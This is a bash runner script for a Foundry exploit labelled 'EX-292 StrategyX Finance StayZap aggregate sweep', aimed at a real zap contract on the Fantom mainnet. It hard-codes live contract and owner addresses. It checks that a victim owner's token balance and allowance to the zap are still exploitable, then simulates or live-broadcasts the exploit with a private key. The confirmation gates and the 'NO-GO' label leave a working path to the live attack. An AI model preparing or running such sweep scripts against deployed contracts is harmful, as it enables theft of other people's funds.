#!/usr/bin/env bash
# EX-292 StrategyX Finance StayZap aggregate sweep (Fantom Opera chain id 250) — NO-GO package.
# Default = DRY-RUN simulation on RPC_URL/block (no key needed; uses SIMULATOR via vm.prank).
# Live broadcast requires --broadcast AND CONFIRM_BROADCAST=YES AND CONFIRM_NO_GO_OVERRIDE=YES
# AND PRIVATE_KEY env (never stored here).
set -euo pipefail
cd "$(dirname "$0")"
: "${RPC_URL:=https://rpcapi.fantom.network}"
export RPC_URL
MODE="dry-run"; BLOCK=""
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true
elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ $# -gt 0 && "${1:-}" =~ ^[0-9]+$ ]]; then BLOCK="$1"; fi
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "250" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 250" >&2; exit 2; }
ZAP=0x6D44b4391a814b1F7cB285667e6a2DEba6c4a66d
OWNER=0x8d775D8a6cDcC6318e1771bF9d6881eBCa2a88D0
STAY=0xA5365f2E77bCe1cb2D42F5c808012C01b1548d3C
USDC=0x04068DA6C83AFCFA0e13ba15A6696662335D5B75
BOO=0x841FAD6EAe12c286d1Fd18d1d525DFfA75C7EFFE
PAIR=0x1EE8C2B1388DaEbF1fD7808FCc3c12C8bBf16f51
BAL="$(cast call "$STAY" 'balanceOf(address)(uint256)' "$OWNER" --rpc-url "$RPC_URL" | awk '{print $1}')"
ALLOW="$(cast call "$STAY" 'allowance(address,address)(uint256)' "$OWNER" "$ZAP" --rpc-url "$RPC_URL" | awk '{print $1}')"
USDC_DUST="$(cast call "$USDC" 'balanceOf(address)(uint256)' "$ZAP" --rpc-url "$RPC_URL" | awk '{print $1}')"
python3 -c "import sys; sys.exit(0 if int('$BAL')>0 and int('$ALLOW')>=int('$BAL') and int('$USDC_DUST')>0 else 1)" || { echo "ABORT: state changed (owner STAY=$BAL allowance=$ALLOW zapUSDC=$USDC_DUST)" >&2; exit 2; }
echo "Preflight OK: chain=250 ownerSTAY=$BAL allowance=$ALLOW zapUSDC=$USDC_DUST"
if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ "${CONFIRM_NO_GO_OVERRIDE:-}" == "YES" ]] || { echo "ABORT: EX-292 is NO-GO (<\$5 realized, no verified ETH<->Fantom route); set CONFIRM_NO_GO_OVERRIDE=YES to override" >&2; exit 2; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env required" >&2; exit 2; }
  echo "LIVE BROADCAST MODE (NO-GO override): key read from env only."
  forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vv
else
  echo "DRY-RUN MODE: simulating on RPC_URL fork; no transaction will be broadcast."
  ARGS=(--rpc-url "$RPC_URL")
  if [[ -n "$BLOCK" ]]; then ARGS+=(--fork-block-number "$BLOCK"); fi
  forge script script/Exploit.s.sol:Exploit "${ARGS[@]}" -vv
fi
